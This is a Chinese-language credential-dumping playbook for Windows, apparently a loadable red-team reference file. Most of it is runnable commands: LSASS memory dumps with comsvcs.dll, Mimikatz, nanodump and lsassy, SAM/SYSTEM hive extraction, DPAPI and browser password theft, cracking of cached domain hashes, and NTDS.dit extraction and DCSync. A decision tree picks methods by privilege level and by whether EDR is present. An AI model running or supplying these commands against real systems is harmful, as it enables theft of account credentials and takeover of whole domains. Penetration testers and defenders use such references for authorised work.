# 凭据导出技术

> **加载判据**：需要 LSASS 导出方法、SAM/SYSTEM 提取、DPAPI 机密、缓存的域凭据，以及 NTDS.dit 提取时加载本文。
## 1. LSASS 内存导出技术

### 方法对比

| 方法 | 工具 | AV 检测风险 | 需要 | 备注 |
|---|---|---|---|---|
| MiniDump（comsvcs.dll） | Windows 内建 DLL | 中 | 管理员 + SeDebugPrivilege | 常被监控 |
| ProcDump | Sysinternals（已签名） | 中-高 | 管理员 | 微软签名，但广为人知 |
| Mimikatz | 自研 | 高 | 管理员 + SeDebugPrivilege | 能力最强，也最易被检测 |
| nanodump | 自研 | 低 | 管理员 + SeDebugPrivilege | 使用 MiniDumpWriteDump 的变体 |
| handlekatz | 自研 | 低 | 管理员 | 克隆 LSASS 句柄后再导出 |
| PPLdump | 自研 | 低 | 管理员 | 绕过 PPL（Protected Process Light） |
| lsassy | 远程（Impacket） | 中 | 管理员级 SMB 访问 | 远程导出并解析，不落盘 |

### comsvcs.dll MiniDump

```cmd
# 找到 LSASS 的 PID
tasklist /fi "imagename eq lsass.exe"

# 使用 comsvcs.dll（Windows 内建 DLL）导出
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump PID C:\temp\lsass.dmp full
```

```powershell
# PowerShell 版本
$lsass = Get-Process lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsass.Id C:\temp\lsass.dmp full
```

### ProcDump（Sysinternals）

```cmd
procdump -ma lsass.exe lsass.dmp -accepteula
```

### Mimikatz（直接读内存）

```cmd
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
mimikatz # sekurlsa::wdigest           & REM WDigest 明文（若已启用）
mimikatz # sekurlsa::kerberos          & REM Kerberos 票据
mimikatz # sekurlsa::msv               & REM NTLM 哈希
```

### nanodump（规避 EDR）

```cmd
# 直接系统调用、unhook NTDLL、避开 API hook
nanodump.exe --write C:\temp\lsass.dmp
nanodump.exe --fork --write C:\temp\lsass.dmp   & REM 先 fork 进程（更隐蔽）
```

### handlekatz

```cmd
# 从其他进程克隆 LSASS 句柄（避免直接打开 LSASS）
handlekatz.exe --pid LSASS_PID --outfile C:\temp\lsass.dmp
```

### 用 lsassy 远程导出

```bash
# 从 Linux 远程导出并解析
lsassy -u administrator -p password TARGET_IP
lsassy -u administrator -H NTLM_HASH TARGET_IP

# 指定导出方法
lsassy -u administrator -p password TARGET_IP -m comsvcs
lsassy -u administrator -p password TARGET_IP -m nanodump
```

### 离线解析导出文件

```bash
# Mimikatz 离线解析
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords

# pypykatz（Python，跨平台）
pypykatz lsa minidump lsass.dmp
```## 2. SAM / SYSTEM / SECURITY 注册表配置单元提取

### 本地提取

```cmd
# reg save（需要管理员权限）
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY

# 卷影副本
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

### 远程提取

```bash
# Impacket secretsdump（远程、内存中操作）
secretsdump.py DOMAIN/administrator:password@TARGET_IP

# 使用哈希
secretsdump.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP

# CrackMapExec
crackmapexec smb TARGET_IP -u administrator -p password --sam
crackmapexec smb TARGET_IP -u administrator -p password --lsa
```

### 离线解析

```bash
# Impacket secretsdump 离线模式
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# 提取本地账户哈希 + 缓存的域凭据 + LSA secrets
```## 3. DPAPI 机密

DPAPI 保护着浏览器密码、Wi-Fi 密钥、凭据管理器条目等。

### 凭据管理器

```cmd
# 列出已保存的凭据
cmdkey /list

# Mimikatz — 导出 DPAPI 凭据
mimikatz # vault::cred
mimikatz # vault::list

# 解密 DPAPI blob
mimikatz # dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\{GUID}
```

### 主密钥提取

```cmd
# 获取用户的 DPAPI 主密钥
mimikatz # sekurlsa::dpapi

# 用域备份密钥解密主密钥（需要 DA）
mimikatz # lsadump::backupkeys /system:DC01.domain.com /export
mimikatz # dpapi::masterkey /in:masterkey_file /pvk:backup_key.pvk
```

### 浏览器凭据

```bash
# SharpChromium（Chrome/Edge 密码）
SharpChromium.exe logins

# SharpDPAPI（较全面的 DPAPI 提取）
SharpDPAPI.exe triage
SharpDPAPI.exe credentials /server:DC01.domain.com   & REM 使用域备份密钥

# 从 Linux 用 Impacket
dpapi.py backupkeys -t DOMAIN/administrator:password@DC01
```## 4. 缓存的域凭据

Windows 会缓存最近 N 次域登录的凭据（默认 10 次）。

```bash
# Impacket secretsdump 会自动提取这些
secretsdump.py DOMAIN/admin:pass@TARGET -just-dc-user cachedcreds

# 格式：$DCC2$10240#username#hash
# 用 hashcat 模式 2100 破解
hashcat -m 2100 cached.txt wordlist.txt
```

```cmd
# Mimikatz
mimikatz # lsadump::cache

# 注册表位置
# HKLM\SECURITY\Cache
```

**注意**：DCC2 哈希破解很慢（GPU 上约 50k/s，而 NTLM 可达数百万每秒）。
## 5. NTDS.DIT 提取（域控）

### 方法 1：ntdsutil（内建）

```cmd
# 创建 IFM（Install From Media）— 包含 NTDS.dit + SYSTEM
ntdsutil "ac i ntds" "ifm" "create full C:\temp\ifm" quit quit

# 从 IFM 中提取
secretsdump.py -ntds C:\temp\ifm\Active\ Directory\ntds.dit \
  -system C:\temp\ifm\registry\SYSTEM LOCAL
```

### 方法 2：卷影副本

```cmd
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

### 方法 3：DCSync（无需访问文件）

```bash
# 全量导出
secretsdump.py DOMAIN/admin:pass@DC01 -just-dc

# 指定用户
secretsdump.py DOMAIN/admin:pass@DC01 -just-dc-user krbtgt

# 使用 Kerberos 认证
export KRB5CCNAME=admin.ccache
secretsdump.py -k -no-pass DC01.domain.com -just-dc
```

### 方法 4：esentutl（占用中复制）

```cmd
esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\temp\ntds.dit
```

### 离线解析

```bash
# 完整提取
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL

# 带历史记录（之前的密码）
secretsdump.py -ntds ntds.dit -system SYSTEM -history LOCAL

# 仅输出 NTLM 哈希（供破解）
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL -outputfile domain_hashes
```## 6. Windows 凭据位置汇总

| 位置 | 内容 | 提取工具 |
|---|---|---|
| LSASS 内存 | NTLM 哈希、Kerberos 票据、明文（WDigest） | Mimikatz、nanodump、lsassy |
| SAM 配置单元 | 本地账户 NTLM 哈希 | reg save + secretsdump |
| SECURITY 配置单元 | LSA secrets、缓存的域凭据 | reg save + secretsdump |
| SYSTEM 配置单元 | Boot key（解密 SAM 必需） | reg save |
| NTDS.dit | 全部域账户哈希 | ntdsutil、VSS、DCSync |
| DPAPI blob | 浏览器密码、Wi-Fi 密钥、凭据管理器 | SharpDPAPI、Mimikatz |
| 凭据管理器 | 已保存的 Windows 凭据 | cmdkey、Mimikatz |
| 组策略首选项 | 遗留的加密密码（cpassword） | gpp-decrypt |
| Unattend.xml / sysprep | 安装密码（base64） | 手工提取 |
| web.config / .config | 连接字符串、API 密钥 | 手工搜索 |
| 注册表自启动项 | 服务账户密码 | reg query |
## 7. 凭据导出决策树

```
需要提取凭据
│
├── 在目标上有本地管理员权限？
│   ├── 导出 LSASS（§1）
│   │   ├── 存在 EDR？→ nanodump 或 handlekatz（更隐蔽）
│   │   ├── 无 EDR → Mimikatz 或 comsvcs.dll（最快）
│   │   └── 仅能远程 → 从 Linux 用 lsassy
│   │
│   ├── 本地哈希 → SAM/SYSTEM 提取（§2）
│   │   ├── 本地 → reg save
│   │   └── 远程 → secretsdump.py 或 CrackMapExec --sam
│   │
│   └── DPAPI 机密 → SharpDPAPI 或 Mimikatz（§3）
│
├── 有域管权限？
│   ├── DCSync → secretsdump.py（§5，最省事，无需访问文件）
│   ├── NTDS.dit 提取 → ntdsutil / VSS（§5）
│   └── 域 DPAPI 备份密钥 → 解密全部用户的 DPAPI（§3）
│
├── 只有 SMB 文件访问（无管理员）？
│   ├── 检查 GPP 密码（SYSVOL 中的 cpassword）
│   ├── 检查含硬编码凭据的脚本
│   └── 检查 unattend.xml / web.config 文件
│
└── 手上只有离线导出文件（.dmp）？
    ├── LSASS 导出 → 离线用 pypykatz / Mimikatz（§1）
    └── SAM+SYSTEM → secretsdump.py LOCAL（§2）
```
